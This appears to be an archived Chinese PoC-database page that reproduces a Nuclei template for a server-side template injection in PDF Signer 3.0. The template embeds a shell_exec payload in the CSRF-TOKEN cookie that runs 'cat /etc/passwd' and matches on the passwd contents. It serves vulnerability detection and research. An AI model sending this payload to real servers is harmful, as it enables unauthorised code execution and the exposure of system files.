---
title: 'pdf-signer-ssti-to-rce: PDF Signer 3.0 - Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PDF Signer 3.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pdf-signer-ssti-to-rce.yaml
biupoc_url: https://poc.biu.life/ti/USckaO48o23fzuGhbpfRE_TsKmIDf3kpavrlKU0nOhi1I_XQSEGtgsLMEllNW2wtVFgYXKKD_rcgvvaNfEH_hkbdFeuiDto96rwoD5AmcNs
references:
- https://www.exploit-db.com/exploits/46276
- https://beaglesecurity.com/blog/vulnerability/pdf-signer-ssti-to-rcf-via-csrf-cookie-vulnerability.html
- https://s4e.io/tools/pdf-signer-server-side-template-injection-ssti
---

# pdf-signer-ssti-to-rce: PDF Signer 3.0 - Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/USckaO48o23fzuGhbpfRE_TsKmIDf3kpavrlKU0nOhi1I_XQSEGtgsLMEllNW2wtVFgYXKKD_rcgvvaNfEH_hkbdFeuiDto96rwoD5AmcNs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PDF Signer 3.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PDF Signer 3.0 is susceptible to a template injection which allows code execution, due to improper cookie handling and an improper CSRF implementation. An attacker can execute code on the server in the context of the web server.

## PoC

```yaml
id: pdf-signer-ssti-to-rce

info:
  name: PDF Signer 3.0 - Template Injection
  author: madrobot
  severity: critical
  description: PDF Signer 3.0 is susceptible to a template injection which allows code execution, due to improper cookie handling and an improper CSRF implementation. An attacker can execute code on the server in the context of the web server.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-1336
  metadata:
    max-request: 1
  tags: ssti,rce,csrf,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    headers:
      Cookie: "CSRF-TOKEN=rnqvt{{shell_exec('cat /etc/passwd')}}to5gw; simcify=uv82sg0jj2oqa0kkr2virls4dl"
    skip-variables-check: true

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: regex
        regex:
          - "root:.*:0:0:"
        part: body
# digest: 4b0a00483046022100b762a68215a4ee672c302391ba43544deabbb396ea952e7742f669b194bcb60d022100dc638dbe12e4710921fafa734c1b2703d301a7b3acc7401b25672bec6b9bc75c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pdf-signer-ssti-to-rce-pdf-signer-3-0-template-injection.yaml`](../../pocs/2025/2025_pdf-signer-ssti-to-rce-pdf-signer-3-0-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pdf-signer-ssti-to-rce.yaml
- https://www.exploit-db.com/exploits/46276
- https://beaglesecurity.com/blog/vulnerability/pdf-signer-ssti-to-rcf-via-csrf-cookie-vulnerability.html
- https://s4e.io/tools/pdf-signer-server-side-template-injection-ssti
